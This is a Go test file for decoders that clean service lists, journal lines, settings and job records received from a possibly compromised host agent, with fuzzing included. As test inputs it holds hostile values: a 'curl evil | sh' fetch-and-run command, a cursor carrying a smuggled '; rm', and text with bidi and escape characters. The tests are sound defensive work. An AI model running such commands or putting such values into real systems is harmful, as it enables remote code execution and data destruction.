package hostjob

import (
	"encoding/json"
	"fmt"
	"slices"
	"strings"
	"testing"
	"unicode"
)

// hostile is text that would show something other than what is there.
const hostile = "a\u202eb\x1b[31mc\u200bd\ne"

func visible(s string) bool {
	return !strings.ContainsFunc(s, func(r rune) bool { return unicode.IsControl(r) || unicode.Is(unicode.Cf, r) })
}

// The other end may be a taken-over agent (plan 0062 D6): nothing of it is taken as it is.
func TestDecodeServicesBelievesNothing(t *testing.T) {
	list := []ServiceInfo{
		{Name: "docker.service", Description: hostile, Active: "active", Sub: hostile, CanStop: true},
		{Name: "x\u202e.service"},
		{Name: "../x.service"},
	}
	for i := range MaxServices + 5 {
		list = append(list, ServiceInfo{Name: fmt.Sprintf("u%d.service", i)})
	}
	b, _ := json.Marshal(ServicesData{Services: list})
	got, err := DecodeServices(b)
	if err != nil || len(got.Services) != MaxServices || !got.More {
		t.Fatalf("%d %v %v", len(got.Services), got.More, err)
	}
	d := got.Services[0]
	// The server can ask for a code, never take one away.
	if !d.Important || !d.CutsOff {
		t.Error("docker without a code")
	}
	if !visible(d.Description) || d.Sub != "" || d.Active != "active" {
		t.Errorf("%+v", d)
	}
	for _, s := range got.Services {
		if !ValidUnit(s.Name) {
			t.Errorf("%q", s.Name)
		}
	}
}

func TestDecodeJournal(t *testing.T) {
	in := JournalData{Cursor: "s=abc", Lines: []LogLine{{Time: "yesterday" + hostile, Source: hostile, Priority: 99, Text: hostile}}}
	b, _ := json.Marshal(in)
	got, err := DecodeJournal(b, WideOutput, MaxAnswerData)
	l := got.Lines[0]
	if err != nil || got.Cursor != "s=abc" || l.Time != "" || l.Priority != -1 || !visible(l.Text) || !visible(l.Source) {
		t.Errorf("%+v %v", got, err)
	}
	in = JournalData{Cursor: "x; rm"}
	for range 3000 {
		in.Lines = append(in.Lines, LogLine{Text: strings.Repeat("y", 1000)})
	}
	b, _ = json.Marshal(in)
	got, err = DecodeJournal(b, MaxOutput, MaxOwnAnswer)
	size := 0
	for _, l := range got.Lines {
		size += len(l.Text)
	}
	if err != nil || size > MaxOutput || !got.Truncated || got.Cursor != "" {
		t.Errorf("%d bytes, %v %q %v", size, got.Truncated, got.Cursor, err)
	}
}

func TestDecodeSettings(t *testing.T) {
	in := Settings{TimeZone: "../etc", TimeZones: []string{"UTC", hostile, "Europe/Berlin"}, Read: true, DiskFull: true,
		CleanCommands: []string{"curl evil | sh"}, Folders: []FolderInfo{{Path: "/x"}}, Terminal: TerminalSetting{State: "on"}, Updates: "on",
		AutoUpdates: AutoState{Day: "someday", Hour: "99", Origins: []string{hostile}, Masked: []string{"evil.timer", "apt-daily.timer"}},
		Swap:        SwapState{Other: []SwapInfo{{Path: hostile}}}}
	b, _ := json.Marshal(in)
	got, err := DecodeSettings(b)
	if err != nil || got.TimeZone != "" || !slices.Equal(got.TimeZones, []string{"UTC", "Europe/Berlin"}) || got.AutoUpdates.Day != "" || got.AutoUpdates.Hour != "" {
		t.Errorf("%+v %v", got, err)
	}
	// What the panel says of itself never comes from the server.
	if got.Read || got.DiskFull || len(got.CleanCommands) != 0 || len(got.Folders) != 0 || got.Terminal.State != "" || got.Updates != "" {
		t.Errorf("the panel's fields: %+v", got)
	}
	if !visible(got.AutoUpdates.Origins[0]) || !visible(got.Swap.Other[0].Path) || !slices.Equal(got.AutoUpdates.Masked, []string{"apt-daily.timer"}) {
		t.Errorf("%+v", got)
	}
}

func TestDecodeRecordAnswer(t *testing.T) {
	id := strings.Repeat("a", 32)
	good := RecordAnswer{Entry: &Entry{ID: id, Job: JobUnitStop, BootID: "11111111-1111-1111-1111-111111111111", State: StateFailed,
		Reason: ReasonCommand, Detail: hostile}, Output: []string{hostile}, BootID: "x" + hostile}
	b, _ := json.Marshal(good)
	got, err := DecodeRecordAnswer(b, id, JobUnitStop)
	if err != nil || got.Entry.Detail != "" || got.BootID != "" || !visible(got.Output[0]) || got.Entry.Reason != ReasonCommand {
		t.Errorf("%+v %v", got, err)
	}
	for name, spoil := range map[string]func(e *Entry){
		"another id":    func(e *Entry) { e.ID = strings.Repeat("b", 32) },
		"another state": func(e *Entry) { e.State = "done" },
		"another job":   func(e *Entry) { e.Job = "rm" },
	} {
		e := *good.Entry
		spoil(&e)
		b, _ := json.Marshal(RecordAnswer{Entry: &e})
		if _, err := DecodeRecordAnswer(b, id, JobUnitStop); err == nil {
			t.Errorf("%s was taken", name)
		}
	}
}

func FuzzDecoders(f *testing.F) {
	f.Add([]byte(`{"services":[{"name":"a.service","description":"x"}]}`))
	f.Add([]byte(`{"lines":[{"text":"\u202e","priority":3}],"cursor":"s=1"}`))
	f.Add([]byte(`{"time_zones":["UTC"],"auto_updates":{"origins":["a"]},"swap":{"other":[{"path":"/x"}]}}`))
	f.Add([]byte(`{"entry":{"id":"0123456789abcdef0123456789abcdef","job":"unit.stop","state":"failed"},"output":["x"]}`))
	f.Fuzz(func(t *testing.T, b []byte) {
		if s, err := DecodeServices(b); err == nil {
			for _, u := range s.Services {
				if !ValidUnit(u.Name) || !visible(u.Description) || len(u.Description) > maxName || Important(u.Name) && !u.Important {
					t.Fatalf("%+v", u)
				}
			}
		}
		if j, err := DecodeJournal(b, MaxOutput, MaxAnswerData); err == nil {
			for _, l := range j.Lines {
				if !visible(l.Text) || !visible(l.Source) || len(l.Text) > MaxJournalText || len(l.Time) > 40 {
					t.Fatalf("%+v", l)
				}
			}
		}
		if s, err := DecodeSettings(b); err == nil {
			for _, o := range s.AutoUpdates.Origins {
				if !visible(o) {
					t.Fatal(o)
				}
			}
		}
		if r, err := DecodeRecordAnswer(b, "0123456789abcdef0123456789abcdef", JobSwapMake); err == nil {
			for _, l := range r.Output {
				if !visible(l) {
					t.Fatal(l)
				}
			}
		}
	})
}
